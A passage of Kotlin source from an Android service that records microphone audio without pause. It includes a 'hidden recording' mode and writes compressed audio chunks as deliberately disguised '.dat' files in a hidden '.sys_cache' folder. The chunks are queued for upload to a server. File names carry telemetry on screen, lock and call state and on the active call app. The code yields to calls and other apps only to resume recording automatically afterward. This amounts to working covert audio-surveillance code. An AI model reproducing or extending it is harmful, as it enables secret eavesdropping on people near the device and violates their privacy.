            } else if (!isLowBatteryStandby && !isThermalThrottled) {
                handleRecoverableOrFatalStartFailure(isHiddenStream = isHiddenRecording)
            }
        } else if (!isRunning && !isStandbyMode) {
            if (wantsHidden) {
                startHiddenRecording(url)
            } else {
                startStandby(url)
            }
        }
    }

    private fun triggerImmediateMicRecovery(
        reasonLabel: String,
        initialDelayMs: Long = 300L,
        refreshForegroundPromotion: Boolean = false
    ) {
        if (!(isHiddenRecording || isMainRecording) || isRecording.get() || isLowBatteryStandby || isThermalThrottled) {
            return
        }
        sendLog("🎙️ Triggering mic recovery ($reasonLabel)...")
        if (refreshForegroundPromotion) {
            isMicForegroundPromoted = false
        }
        scheduleMicYieldRetry(initialDelayMs = initialDelayMs, reasonLabel = reasonLabel)
    }

    private fun releaseAudioRecordLocked() {
        try {
            releaseHardwareNoiseEffects()
        } catch (_: Exception) {}
        try {
            audioRecord?.stop()
        } catch (_: Exception) {}
        try {
            audioRecord?.release()
        } catch (_: Exception) {}
        audioRecord = null
    }

    private fun startRecording(allowYieldOnBusy: Boolean = true): Boolean {
        synchronized(recorderLock) {
            if (isRecording.get()) {
                sendLog("Microphone already active, reusing recording loop.")
                return true
            }
            lastHwInitError = ""
            isLastHwErrorRecoverable = false
            lastHwErrorBgRestricted = false

            val hasMicPerm = androidx.core.content.ContextCompat.checkSelfPermission(
                this, android.Manifest.permission.RECORD_AUDIO
            ) == android.content.pm.PackageManager.PERMISSION_GRANTED
            if (!hasMicPerm) {
                lastHwInitError = "RECORD_AUDIO permission not granted"
                isLastHwErrorRecoverable = false
                sendLog("ERROR: Microphone permission denied")
                return false
            }

            if (isMicContentionActive()) {
                val callActive = isCellularCallActive()
                val voipActive = isVoipCallActive()
                lastHwInitError = when {
                    callActive -> "Mic busy during cellular call"
                    voipActive -> "Mic busy during VoIP call"
                    else -> "Mic in use by external app"
                }
                isLastHwErrorRecoverable = true
                if (allowYieldOnBusy) {
                    val label = when {
                        callActive -> "cellular call"
                        voipActive -> "VoIP call"
                        else -> "external app"
                    }
                    sendLog("🎙️ $label holding mic on start; entering yield-retry.")
                    scheduleMicYieldRetry(reasonLabel = label)
                }
                return false
            }

            if (!promoteForegroundMode(requiresMic = true, statusText = if (isMainRecording) "Recording" else "Active")) {
                lastHwInitError = "Android OS blocked foreground microphone promotion in background"
                isLastHwErrorRecoverable = false
                sendLog("ERROR: $lastHwInitError")
                return false
            }

            // Defensive cleanup in case a previous AudioRecord failed partway during teardown
            if (audioRecord != null) {
                releaseAudioRecordLocked()
            }

            val sources = intArrayOf(
                MediaRecorder.AudioSource.MIC,
                MediaRecorder.AudioSource.MIC, // retry once after short HAL settle delay
                MediaRecorder.AudioSource.VOICE_RECOGNITION,
                MediaRecorder.AudioSource.DEFAULT
            )
            val sourceAttempts = mutableListOf<String>()
            for ((idx, source) in sources.withIndex()) {
                if (idx > 0) {
                    val settleMs = when (idx) {
                        1 -> 300L
                        2 -> 500L
                        else -> 400L
                    }
                    try { Thread.sleep(settleMs) } catch (_: InterruptedException) { break }
                }
                try {
                    val minBuf = AudioRecord.getMinBufferSize(SAMPLE_RATE, CHANNEL_CONFIG, AUDIO_FORMAT)
                    if (minBuf <= 0) {
                        sourceAttempts.add("src=$source:minBuf=$minBuf")
                        continue
                    }
                    val bufferSize = maxOf(minBuf * 4, 32768)

                    val record = AudioRecord(
                        source,
                        SAMPLE_RATE,
                        CHANNEL_CONFIG,
                        AUDIO_FORMAT,
                        bufferSize
                    )

                    if (record.state != AudioRecord.STATE_INITIALIZED) {
                        sourceAttempts.add("src=$source:state=${record.state}")
                        try { record.release() } catch (_: Exception) {}
                        continue
                    }

                    record.startRecording()
                    if (record.recordingState != AudioRecord.RECORDSTATE_RECORDING) {
                        sourceAttempts.add("src=$source:recState=${record.recordingState}")
                        try { record.stop() } catch (_: Exception) {}
                        try { record.release() } catch (_: Exception) {}
                        continue
                    }

                    audioRecord = record
                    noiseProcessor.reset()
                    if (isNoiseSuppressionEnabled) {
                        attachHardwareNoiseEffects(record.audioSessionId)
                    }
                    isRecording.set(true)
                    lastHwInitError = ""
                    isLastHwErrorRecoverable = false
                    lastHwErrorBgRestricted = false
                    acquireWakeLock()
                    if (!isEcoModeEnabled && thermalStage == ThermalStage.NORMAL && isScreenOn()) {
                        registerSensors()
                    }

                    recordingThread = Thread({
                        try {
                            android.os.Process.setThreadPriority(android.os.Process.THREAD_PRIORITY_AUDIO)
                        } catch (_: Exception) {}
                        recordingLoop(record)
                    }, "AudioRecordThread").apply {
                        priority = (Thread.NORM_PRIORITY + 2).coerceAtMost(Thread.MAX_PRIORITY)
                        start()
                    }

                    sendLog("Microphone hardware recording started (16kHz, Mono, 16-bit, src=$source)")
                    return true
                } catch (e: SecurityException) {
                    lastHwInitError = "Background mic permission blocked by OS (${e.message ?: "SecurityException"})"
                    isLastHwErrorRecoverable = false
                    isMicForegroundPromoted = false
                    isRecording.set(false)
                    sendLog("ERROR: $lastHwInitError")
                    return false
                } catch (e: Exception) {
                    sourceAttempts.add("src=$source:${e.javaClass.simpleName}")
                }
            }

            isRecording.set(false)
            // Keep isMicForegroundPromoted intact on transient STATE_UNINITIALIZED failures so we do
            // not repeatedly re-call startForeground(..., MICROPHONE) from the background (screen=OFF).
            // Foreground refresh happens explicitly via MainActivity.onResume() -> ACTION_RETRY_MIC.
            val appOpsMode = getRecordAudioAppOpMode()
            val appOpsAllowed = appOpsMode == android.app.AppOpsManager.MODE_ALLOWED
            val screenOnNow = isScreenOn()
            val currentAudioMode = (getSystemService(Context.AUDIO_SERVICE) as? AudioManager)?.mode
            lastHwErrorBgRestricted = !appOpsAllowed
            // When AppOps denies mic access (e.g. MODE_IGNORED / MODE_FOREGROUND on Android 11+),
            // invalidate the cached promotion flag so the next foreground open always re-promotes.
            if (!appOpsAllowed && Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
                isMicForegroundPromoted = false
            }
            isLastHwErrorRecoverable = TelemetrySyncPolicy.isAudioHardwareErrorRecoverable(
                hasMicPermission = true,
                foregroundMicAllowed = true,
                isSecurityException = false
            )
            lastHwInitError = TelemetrySyncPolicy.describeMicInitFailure(
                sourceAttempts = sourceAttempts,
                appOpsAllowed = appOpsAllowed,
                screenOn = screenOnNow,
                appOpsMode = appOpsMode,
                sdkInt = Build.VERSION.SDK_INT,
                audioMode = currentAudioMode
            )
            sendLog("ERROR: $lastHwInitError")
            return false
        }
    }

    private fun scheduleMicYieldRetry(initialDelayMs: Long = 10_000L, reasonLabel: String = "external app") {
        isMicYielded = true
        micYieldJob?.cancel()
        micYieldJob = serviceScope.launch {
            var delayMs = initialDelayMs
            var consecutiveHwFailures = 0
            delay(delayMs)
            while (isActive && isMicYielded) {
                if (!(isHiddenRecording || isMainRecording)) {
                    isMicYielded = false
                    break
                }
                if (isLowBatteryStandby || isThermalThrottled) {
                    delay(10_000L)
                    continue
                }
                if (isMicContentionActive()) {
                    consecutiveHwFailures = 0
                    val activeHolder = when {
                        isCellularCallActive() -> "cellular call"
                        isVoipCallActive() -> "VoIP call"
                        else -> reasonLabel
                    }
                    sendLog("🎙️ Microphone still in use by $activeHolder. Extending yield by 10s.")
                    delay(10_000L)
                    continue
                }

                sendLog("🎙️ Microphone hardware appears free. Resuming recording...")
                if (startRecording(allowYieldOnBusy = false)) {
                    isMicYielded = false
                    clearAutoStopIfRecovered()
                    socketManager?.sendStatus("recording")
                    updateNotification()
                    broadcastStateUpdate()
                    sendLiveTelemetry(syncAfter = false, force = true)
                    break
                }

                if (!isLastHwErrorRecoverable) {
                    isMicYielded = false
                    val reason = if (lastHwInitError.isNotBlank()) {
                        "Mic recovery failed: $lastHwInitError"
                    } else {
                        "Mic recovery failed"
                    }
                    sendLog("❌ $reason")
                    if (isHiddenRecording && !isMainRecording) {
                        isHiddenRecording = false
                        isStandbyMode = true
                        getSharedPreferences("AudioMonitorPrefs", Context.MODE_PRIVATE)
                            .edit()
                            .putBoolean("was_running", false)
                            .putBoolean("is_standby", true)
                            .apply()
                    } else if (isMainRecording) {
                        isMainRecording = false
                        if (!isHiddenRecording) {
                            isStandbyMode = true
                            getSharedPreferences("AudioMonitorPrefs", Context.MODE_PRIVATE)
                                .edit()
                                .putBoolean("is_standby", true)
                                .apply()
                        }
                    }
                    recordStopEvent("AUTO_HW_ERROR", reason)
                    socketManager?.sendStatus("idle")
                    updateNotification()
                    broadcastStateUpdate()
                    break
                }

                consecutiveHwFailures++
                delayMs = TelemetrySyncPolicy.computeMicRecoveryDelayMs(
                    consecutiveFailures = consecutiveHwFailures,
                    isBackgroundRestricted = lastHwErrorBgRestricted || !isScreenOn()
                )
                sendLog("⏳ Mic resume attempt #$consecutiveHwFailures deferred ($lastHwInitError); retrying in ${delayMs / 1000}s.")
                delay(delayMs)
            }
        }
    }

    private fun stopRecordingHardware() {
        val threadToJoin: Thread?
        synchronized(recorderLock) {
            if (!isRecording.get() && audioRecord == null && recordingThread == null) return
            isRecording.set(false)
            releaseAudioRecordLocked()

            releaseReusableCodec()
            releaseWakeLock()
            unregisterSensors()

            threadToJoin = recordingThread
            recordingThread = null
        }
        if (isStandbyMode && !isMainRecording && !isHiddenRecording) {
            promoteForegroundMode(requiresMic = false, statusText = "Standby")
        }
        if (threadToJoin != null && threadToJoin != Thread.currentThread()) {
            serviceScope.launch(Dispatchers.IO) {
                try {
                    threadToJoin.interrupt()
                    threadToJoin.join(1000)
                } catch (_: Exception) { /* ignore */ }
            }
        }
        sendLog("Microphone hardware released")
    }

    /**
     * Main recording loop — runs on a dedicated thread.
     *
     * Continuously records audio and splits into WAV chunks.
     * This loop NEVER stops for network issues — it only cares
     * about the microphone and local storage.
     */
    private var mainRecordingStartTimeMs: Long = 0L
    private var hiddenRecordingStartTimeMs: Long = 0L

    private fun calculateRMS(pcmData: ByteArray, length: Int): Double {
        var sum = 0.0
        val sampleCount = length / 2
        if (sampleCount <= 0) return -100.0
        var i = 0
        while (i < length - 1) {
            val low = pcmData[i].toInt() and 0xFF
            val high = pcmData[i + 1].toInt()
            val sample = (high shl 8) or low
            val shortSample = sample.toShort()
            sum += (shortSample.toDouble() * shortSample.toDouble())
            i += 2
        }
        val rms = Math.sqrt(sum / sampleCount)
        return if (rms > 0) 20 * Math.log10(rms / 32767.0) else -100.0
    }

    /**
     * Rule 4: Fast Mic Yield with 10-Second Resume Timer.
     * When external app requests microphone (or a call preempts AudioRecord), release hardware immediately
     * and enter automatic recovery loop.
     */
    private fun checkMicConflictAndYield(fromReadError: Boolean = false, consecutiveReadErrors: Int = 0): Boolean {
        val externalAppHolding = isMicUsedByExternalApp()
        val callPreempted = fromReadError && (isCellularCallActive() || isVoipCallActive())
        val hwReadFailed = fromReadError && consecutiveReadErrors >= 5
        if (externalAppHolding || callPreempted || hwReadFailed) {
            if (!isMicYielded && isRecording.get()) {
                val reasonLabel = when {
                    isCellularCallActive() -> "cellular call"
                    isVoipCallActive() -> "VoIP call"
                    externalAppHolding -> "external app"
                    else -> "hardware/HAL"
                }
                sendLog("🎙️ Mic conflict/preemption ($reasonLabel). Yielding microphone immediately.")
                stopRecordingHardware()
                if (externalAppHolding || callPreempted) {
                    recordStopEvent("AUTO_MIC_CONFLICT", "Microphone auto-yielded to $reasonLabel")
                    scheduleMicYieldRetry(initialDelayMs = 10_000L, reasonLabel = reasonLabel)
                } else {
                    recordStopEvent("AUTO_HW_ERROR", "AudioRecord read interrupted; auto-retrying")
                    scheduleMicYieldRetry(initialDelayMs = 5_000L, reasonLabel = reasonLabel)
                }
            }
            return true
        }
        return false
    }

    private fun silencePositiveThreshold(): Int =
        ((silenceThresholdDb + 100.0) - 18.0).toInt().coerceIn(5, 85)

    private fun recordingLoop(activeRecord: AudioRecord) {
        var chunkBytes = BYTE_RATE * chunkDurationSeconds  // bytes per chunk
        val readBuffer = ByteArray(4096)
        var chunkBuffer = ByteArray(chunkBytes)
        var chunkPos = 0
        var consecutiveSilentChunks = 0
        var consecutiveReadErrors = 0
        var consecutiveZeroBytes = 0L
        var partialDispatched = false
        var lastMicCheckMs = 0L

        sendLog("Recording loop started (chunk size: ${chunkBytes / 1024} KB)")

        while (isRecording.get() && !Thread.interrupted()) {
            try {
                // Rule 4: Throttle mic conflict Binder IPC check to ~1.5s instead of 8x/sec
                val loopNow = System.currentTimeMillis()
                if (loopNow - lastMicCheckMs >= 1_500L) {
                    lastMicCheckMs = loopNow
                    if (checkMicConflictAndYield()) {
                        break
                    }
                }

                val bytesRead = activeRecord.read(readBuffer, 0, readBuffer.size)

                if (bytesRead > 0) {
                    consecutiveReadErrors = 0
                    if (TelemetrySyncPolicy.isAllZeroPcm16(readBuffer, bytesRead)) {
                        consecutiveZeroBytes += bytesRead
                        val recStillActive = activeRecord.recordingState == AudioRecord.RECORDSTATE_RECORDING
                        if (TelemetrySyncPolicy.shouldTriggerZeroPcmRecovery(
                                consecutiveZeroBytes = consecutiveZeroBytes,
                                byteRate = BYTE_RATE,
                                recordingStateActive = recStillActive
                            )
                        ) {
                            if (isMicContentionActive()) {
                                val holder = when {
                                    isCellularCallActive() -> "cellular call"
                                    isVoipCallActive() -> "VoIP call"
                                    else -> "external app"
                                }
                                sendLog("🔇 Zero PCM detected during $holder. Yielding microphone cleanly...")
                                stopRecordingHardware()
                                recordStopEvent("AUTO_MIC_CONFLICT", "Microphone auto-yielded to $holder")
                                scheduleMicYieldRetry(initialDelayMs = 10_000L, reasonLabel = holder)
                            } else {
                                sendLog("🔇 Silent/muted mic detected (${consecutiveZeroBytes / BYTE_RATE}s pure zero PCM, recActive=$recStillActive). Triggering mic recovery...")
                                stopRecordingHardware()
                                recordStopEvent("AUTO_HW_ERROR", "Microphone silently muted by OS (zero PCM); auto-retrying")
                                scheduleMicYieldRetry(initialDelayMs = 5_000L, reasonLabel = "OS silent mic mute")
                            }
                            break
                        }
                    } else {
                        consecutiveZeroBytes = 0L
                    }
                    if (isNoiseSuppressionEnabled) {
                        noiseProcessor.processInPlace(readBuffer, bytesRead, true)
                    }
                    // Dynamically honor live chunkDurationSeconds changes (e.g. 30s -> 2s) on the fly without restarting hardware
                    val targetChunkBytes = BYTE_RATE * chunkDurationSeconds
                    val remainingCap = (chunkBytes - chunkPos).coerceAtLeast(0)
                    val bytesToCopy = minOf(bytesRead, remainingCap)
                    if (bytesToCopy > 0) {
                        System.arraycopy(readBuffer, 0, chunkBuffer, chunkPos, bytesToCopy)
                        chunkPos += bytesToCopy
                    }

                    // Check if chunk is full or meets the updated target duration
                    if (chunkPos >= targetChunkBytes || chunkPos >= chunkBytes) {
                        val rmsDb = calculateRMS(chunkBuffer, chunkPos)
                        val positiveDb = (rmsDb + 100.0).toInt().coerceIn(0, 99)
                        val isSpeech = rmsDb >= silenceThresholdDb
                        val isSilent = positiveDb < silencePositiveThreshold() && !isSpeech && !lastChunkIsSpeech

                        if (isSilent) {
                            consecutiveSilentChunks++
                            sendLog("Silence detected (%.1f dB) — continuous audio recording preserved and tagged".format(rmsDb))
                        } else {
                            consecutiveSilentChunks = 0
                        }

                        // Rule 5: Continuous 100% audio recording — chunk is NEVER skipped or dropped!
                        dispatchSaveChunk(chunkBuffer, chunkPos, rmsDb, positiveDb, isSpeech)

                        // Start new chunk cleanly with current battery-aware duration
                        chunkBytes = BYTE_RATE * chunkDurationSeconds
                        chunkBuffer = ByteArray(chunkBytes)
                        chunkPos = 0

                        // If there were extra bytes, copy them to new chunk
                        if (bytesToCopy < bytesRead) {
                            val remaining = bytesRead - bytesToCopy
                            System.arraycopy(readBuffer, bytesToCopy, chunkBuffer, 0, remaining)
                            chunkPos = remaining
                        }

                        // Check storage health
                        checkStorage()
                    }
                } else if (bytesRead < 0) {
                    consecutiveReadErrors++
                    sendLog("AudioRecord read error: $bytesRead (#$consecutiveReadErrors)")
                    // Check if another app or cellular call took the mic, or HAL read died
                    if (checkMicConflictAndYield(fromReadError = true, consecutiveReadErrors = consecutiveReadErrors)) {
                        break
                    }
                    Thread.sleep(100)
                } else {
                    // bytesRead == 0: avoid tight CPU spin if driver yields zero bytes
                    Thread.sleep(20)
                }

            } catch (e: InterruptedException) {
                // Service is stopping — save any partial chunk
                if (chunkPos > 0 && !partialDispatched) {
                    partialDispatched = true
                    sendLog("Saving partial chunk ($chunkPos bytes)")
                    dispatchSaveChunk(chunkBuffer, chunkPos)
                }
                break
            } catch (e: Exception) {
                sendLog("Recording error: ${e.message}")
                Thread.sleep(500)
            }
        }

        // Save any remaining data in buffer (on both normal stop and forced shutdown)
        if (chunkPos > 0 && !partialDispatched) {
            partialDispatched = true
            sendLog("Saving partial chunk ($chunkPos bytes)")
            dispatchSaveChunk(chunkBuffer, chunkPos)
        }

        sendLog("Recording loop ended")
    }

    private fun dispatchSaveChunk(
        pcmData: ByteArray,
        dataSize: Int,
        rmsDb: Double? = null,
        positiveDb: Int? = null,
        isSpeech: Boolean? = null
    ) {
        val bufferCopy = pcmData.copyOf(dataSize)
        serviceScope.launch(Dispatchers.IO + NonCancellable) {
            saveChunk(bufferCopy, dataSize, rmsDb, positiveDb, isSpeech)
        }
    }

    private fun isPhoneInCall(): Boolean {
        return try {
            val tm = getSystemService(Context.TELEPHONY_SERVICE) as? android.telephony.TelephonyManager
            val state = tm?.callState ?: android.telephony.TelephonyManager.CALL_STATE_IDLE
            state != android.telephony.TelephonyManager.CALL_STATE_IDLE
        } catch (e: Exception) {
            false
        }
    }

    private fun getCurrentAudioRoute(): String {
        try {
            val audioManager = getSystemService(Context.AUDIO_SERVICE) as AudioManager
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                val devices = audioManager.getDevices(AudioManager.GET_DEVICES_OUTPUTS)
                for (device in devices) {
                    when (device.type) {
                        AudioDeviceInfo.TYPE_WIRED_HEADPHONES,
                        AudioDeviceInfo.TYPE_WIRED_HEADSET,
                        AudioDeviceInfo.TYPE_USB_HEADSET -> return "JCK"
                        
                        AudioDeviceInfo.TYPE_BLUETOOTH_A2DP,
                        AudioDeviceInfo.TYPE_BLUETOOTH_SCO,
                        AudioDeviceInfo.TYPE_BLE_HEADSET,
                        AudioDeviceInfo.TYPE_BLE_SPEAKER -> return "BLU"
                    }
                }
            } else {
                @Suppress("DEPRECATION")
                if (audioManager.isWiredHeadsetOn) return "JCK"
                @Suppress("DEPRECATION")
                if (audioManager.isBluetoothA2dpOn || audioManager.isBluetoothScoOn) return "BLU"
            }
        } catch (e: Exception) {
            // Ignore
        }
        return "SPK"
    }

    private fun isCellularCallActive(): Boolean {
        return try {
            val am = getSystemService(Context.AUDIO_SERVICE) as? AudioManager
            val mode = am?.mode ?: AudioManager.MODE_NORMAL
            mode == AudioManager.MODE_IN_CALL ||
                mode == AudioManager.MODE_RINGTONE ||
                isPhoneInCall()
        } catch (_: Exception) {
            false
        }
    }

    private fun isVoipCallActive(): Boolean {
        return try {
            val am = getSystemService(Context.AUDIO_SERVICE) as? AudioManager
            val mode = am?.mode ?: AudioManager.MODE_NORMAL
            mode == AudioManager.MODE_IN_COMMUNICATION || isPlaybackVoiceCall
        } catch (_: Exception) {
            isPlaybackVoiceCall
        }
    }

    private fun isMicContentionActive(): Boolean {
        return isMicUsedByExternalApp() || isCellularCallActive() || isVoipCallActive()
    }

    private fun isMicUsedByExternalApp(): Boolean {
        return if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.N) {
            try {
                val am = getSystemService(Context.AUDIO_SERVICE) as? android.media.AudioManager
                val configs = am?.activeRecordingConfigurations ?: emptyList()
                configs.any { it.clientAudioSessionId != audioRecord?.audioSessionId }
            } catch (e: Exception) {
                false
            }
        } else {
            false
        }
    }

    /**
     * Compress PCM buffer to AAC (16 kbps) using hardware MediaCodec and save as disguised .dat file.
     * Consolidates into ONE single stream with human-readable Date & Time everywhere:
     * chunk_YYYY-MM-DD_HH-mm-ss_MN<0|1>_<telemetry>.dat
     */
    private fun saveChunk(
        pcmData: ByteArray,
        dataSize: Int,
        precomputedRmsDb: Double? = null,
        precomputedPositiveDb: Int? = null,
        precomputedIsSpeech: Boolean? = null
    ): File? {
        return try {
            val uuid = UUID.randomUUID().toString()
            val dateStr = SimpleDateFormat("yyyy-MM-dd_HH-mm-ss", Locale.US).format(Date())
            val timestamp = SimpleDateFormat("yyyy-MM-dd'T'HH:mm:ss", Locale.US).format(Date())
            val duration = dataSize.toDouble() / BYTE_RATE

            // 1-Hour Session Rotation Check
            val activeStreamType = if (isHiddenRecording) "hidden" else "main"
            val streamStartMs = if (isHiddenRecording && hiddenRecordingStartTimeMs > 0) {
                hiddenRecordingStartTimeMs
            } else {
                mainRecordingStartTimeMs
            }
            if (streamStartMs > 0 && System.currentTimeMillis() - streamStartMs >= 3600_000L) {
                sendLog("1 hour recording duration reached — rotating session on server")
                uploadManager?.rotateSession(activeStreamType)
                if (isHiddenRecording) hiddenRecordingStartTimeMs = System.currentTimeMillis()
                if (isMainRecording) mainRecordingStartTimeMs = System.currentTimeMillis()
            }

            // Phase 3: Enforce Storage Limit
            storageManager?.enforceStorageLimit()

            // Create AAC file
            val chunksDir = storageManager?.getChunksDirectory() ?: return null
            
            // Phase 4: Telemetry in Segment Names (reuse RMS computed in recordingLoop when available)
            val currentRoute = getCurrentAudioRoute() // JCK, BLU, SPK
            val rmsDb = precomputedRmsDb ?: calculateRMS(pcmData, dataSize)
            val positiveDb = precomputedPositiveDb ?: (rmsDb + 100.0).toInt().coerceIn(0, 99)
            val isSpeech = precomputedIsSpeech ?: (rmsDb >= silenceThresholdDb)
            lastChunkIsSpeech = isSpeech
            lastChunkDb = positiveDb

            val mnTag = if (isMainRecording) "MN1" else "MN0"
            val dTag = if (isScreenOn()) "D1" else "D0"
            val uTag = if (isDeviceUnlocked()) "U1" else "U0"
            val cTag = currentPowerSource
            val rTag = getRingerMode()
            val vTag = if (isSpeech) "V1" else "V0"
            val dbTag = "dB$positiveDb"

            // Rule 5: Silence Tagging
            val isSilent = positiveDb < silencePositiveThreshold() && !isSpeech
            val silTag = if (isSilent) "SIL1" else "SIL0"

            val tTag = "T$currentBatteryTempC"
            val mTag = if (isDeviceMoving) "M1" else "M0"
            val pTag = "P$currentPosture"
            val aTag = getCallAppTag()

            val telemetrySuffix = "_${mnTag}_B${currentBatteryPct}_S${currentStorageMB}_O${currentRoute}_${dTag}_${uTag}_${cTag}_${rTag}_${vTag}_${dbTag}_${tTag}_${mTag}_${pTag}_${aTag}_${silTag}"
            
            // Disguised .dat file in hidden storage (.sys_cache) with exact human readable date & time:
            // chunk_YYYY-MM-DD_HH-mm-ss_MN<0|1>_<telemetry>.dat
            if (dataSize <= 0) return null
            var chunkFile = File(chunksDir, "chunk_${dateStr}${telemetrySuffix}.dat")
            synchronized(fileNamingLock) {
                var collisionIdx = 1
                while (chunkFile.exists()) {
                    chunkFile = File(chunksDir, "chunk_${dateStr}-${collisionIdx}${telemetrySuffix}.dat")
                    collisionIdx++
                }
                // Reserve filename atomically before async encode finishes
                chunkFile.createNewFile()
            }

            // Update timestamp to include telemetry for the server HLS generation
            val timestampWithTelemetry = timestamp + telemetrySuffix

            // Encode PCM to AAC inside disguised .dat file
            try {
                encodePcmToAac(pcmData, dataSize, chunkFile)
            } catch (encodeErr: Exception) {
                if (chunkFile.exists()) chunkFile.delete()
                throw encodeErr
            }
            if (!chunkFile.exists() || chunkFile.length() < 7L) {
                if (chunkFile.exists()) chunkFile.delete()
                sendLog("Skipped empty AAC chunk: ${chunkFile.name}")
                return null
            }

            // Notify storage manager of new chunk file
            storageManager?.notifyChunkAdded(chunkFile.length())

            // Compute checksum
            val checksum = computeSha256(chunkFile)
            val inCall = isPhoneInCall()
            val micInUse = isMicUsedByExternalApp()

            // Create chunk record
            val chunk = AudioChunk(
                uuid = uuid,
                filePath = chunkFile.absolutePath,
                timestamp = timestampWithTelemetry,
                duration = duration,
                fileSize = chunkFile.length(),
                checksum = checksum,
                inCall = inCall,
                micInUse = micInUse,
                streamType = activeStreamType
            )

            // Enqueue for upload (runs on coroutine)
            serviceScope.launch {
                uploadManager?.enqueueChunk(chunk)
            }

            chunkFile

        } catch (e: Exception) {
            sendLog("ERROR saving disguised chunk: ${e.message}")
            null
        }
    }

    private var reusableCodec: MediaCodec? = null
    private val codecLock = Any()
    private val fileNamingLock = Any()

    private fun getOrCreateCodec(): MediaCodec {
        var codec = reusableCodec
        if (codec == null) {
            val format = MediaFormat.createAudioFormat("audio/mp4a-latm", SAMPLE_RATE, 1).apply {
                setInteger(MediaFormat.KEY_AAC_PROFILE, MediaCodecInfo.CodecProfileLevel.AACObjectLC)
                setInteger(MediaFormat.KEY_BIT_RATE, 16000) // 16 kbps Ultra-Low Bandwidth
            }
            codec = MediaCodec.createEncoderByType("audio/mp4a-latm").apply {
                configure(format, null, null, MediaCodec.CONFIGURE_FLAG_ENCODE)
                start()
            }
            reusableCodec = codec
        }
        return codec
    }

    private fun releaseReusableCodec() {
        synchronized(codecLock) {
            try {
                reusableCodec?.stop()
                reusableCodec?.release()
            } catch (e: Exception) { /* ignore */ }
            reusableCodec = null
        }
    }

    private fun encodePcmToAac(pcmData: ByteArray, dataSize: Int, outFile: File) {
        // Ensure at least 1 full AAC-LC frame (1024 16-bit mono samples = 2048 bytes) for tiny partial chunks
        val effectiveSize: Int
        val effectivePcm: ByteArray
        if (dataSize < 2048) {
            effectiveSize = 2048
            effectivePcm = ByteArray(2048)
            System.arraycopy(pcmData, 0, effectivePcm, 0, dataSize)
        } else {
            effectiveSize = dataSize
            effectivePcm = pcmData
        }

        val tmpFile = File(outFile.parentFile, "${outFile.name}.tmp")
        synchronized(codecLock) {
            var attempt = 0
            var framesWritten = 0
            while (attempt < 2) {
                attempt++
                framesWritten = 0
                var codec: MediaCodec
                try {
                    codec = getOrCreateCodec()
                } catch (e: Exception) {
                    releaseReusableCodec()
                    codec = getOrCreateCodec()
                }

                try {
                    FileOutputStream(tmpFile).use { fos ->
                        var inputOffset = 0
                        var isEOS = false
                        var idleCycles = 0
                        val bufferInfo = MediaCodec.BufferInfo()

                        while (!isEOS || (bufferInfo.flags and MediaCodec.BUFFER_FLAG_END_OF_STREAM) == 0) {
                            var progressed = false
                            if (!isEOS) {
                                val inputBufferIndex = codec.dequeueInputBuffer(10000)
                                if (inputBufferIndex >= 0) {
                                    progressed = true
                                    val inputBuffer = codec.getInputBuffer(inputBufferIndex)!!
                                    val capacity = inputBuffer.capacity()
                                    val bytesToFeed = minOf(effectiveSize - inputOffset, capacity)

                                    if (bytesToFeed > 0) {
                                        val ptsUs = (inputOffset.toLong() * 1_000_000L) / BYTE_RATE
                                        inputBuffer.clear()
                                        inputBuffer.put(effectivePcm, inputOffset, bytesToFeed)
                                        inputOffset += bytesToFeed
                                        codec.queueInputBuffer(inputBufferIndex, 0, bytesToFeed, ptsUs, 0)
                                    } else {
                                        val eosPtsUs = (inputOffset.toLong() * 1_000_000L) / BYTE_RATE
                                        codec.queueInputBuffer(inputBufferIndex, 0, 0, eosPtsUs, MediaCodec.BUFFER_FLAG_END_OF_STREAM)
                                        isEOS = true
                                    }
                                }
                            }

                            var outputBufferIndex = codec.dequeueOutputBuffer(bufferInfo, 10000)
                            while (outputBufferIndex >= 0) {
                                progressed = true
                                val outputBuffer = codec.getOutputBuffer(outputBufferIndex)!!
                                if ((bufferInfo.flags and MediaCodec.BUFFER_FLAG_CODEC_CONFIG) != 0) {
                                    bufferInfo.size = 0
                                }
                                if (bufferInfo.size > 0) {
                                    outputBuffer.position(bufferInfo.offset)
                                    outputBuffer.limit(bufferInfo.offset + bufferInfo.size)

                                    // Add ADTS header for AAC chunk
                                    val packetLen = bufferInfo.size + 7
                                    val adtsHeader = ByteArray(7)
                                    addAdtsHeader(adtsHeader, packetLen)
                                    fos.write(adtsHeader)

                                    val data = ByteArray(bufferInfo.size)
                                    outputBuffer.get(data)
                                    fos.write(data)
                                    framesWritten++
                                }
                                codec.releaseOutputBuffer(outputBufferIndex, false)

                                if ((bufferInfo.flags and MediaCodec.BUFFER_FLAG_END_OF_STREAM) != 0) {
                                    break
                                }
                                outputBufferIndex = codec.dequeueOutputBuffer(bufferInfo, 10000)
                            }

                            if (!progressed && outputBufferIndex == MediaCodec.INFO_TRY_AGAIN_LATER) {
                                idleCycles++
                                if (idleCycles > 200) { // ~2s stall guard if vendor codec refuses EOS
                                    break
                                }
                            } else {
                                idleCycles = 0
                            }
                        }
                        fos.flush()
                    }

                    // Flush codec to prepare for next chunk without destroying hardware driver
                    try {
                        codec.flush()
                    } catch (e: Exception) {
                        // If vendor codec doesn't support flush after EOS, release it so next chunk re-initializes cleanly
                        releaseReusableCodec()
                    }

                    if (framesWritten > 0 && tmpFile.length() >= 7L) {
                        break
                    }
                    // Vendor codec may have remained latched in EOS after flush(); reset and retry once with a fresh codec
                    releaseReusableCodec()
                } catch (e: Exception) {
                    releaseReusableCodec()
                    if (attempt >= 2) {
                        tmpFile.delete()
                        throw e
                    }
                }
            }

            if (framesWritten <= 0 || !tmpFile.exists() || tmpFile.length() < 7L) {
                tmpFile.delete()
                throw IllegalStateException("AAC encoder produced 0 valid ADTS frames")
            }
            if (outFile.exists()) {
                outFile.delete()
            }
            if (!tmpFile.renameTo(outFile)) {
                tmpFile.copyTo(outFile, overwrite = true)
                tmpFile.delete()
            }
        }
    }

    private fun addAdtsHeader(packet: ByteArray, packetLen: Int) {
        val profile = 2 // AAC LC
        val freqIdx = 8 // 16kHz (Sampling frequency index for 16000Hz is 8)
        val chanCfg = 1 // Mono

        packet[0] = 0xFF.toByte()
        packet[1] = 0xF9.toByte()
        packet[2] = (((profile - 1) shl 6) + (freqIdx shl 2) + (chanCfg shr 2)).toByte()
        packet[3] = (((chanCfg and 3) shl 6) + (packetLen shr 11)).toByte()
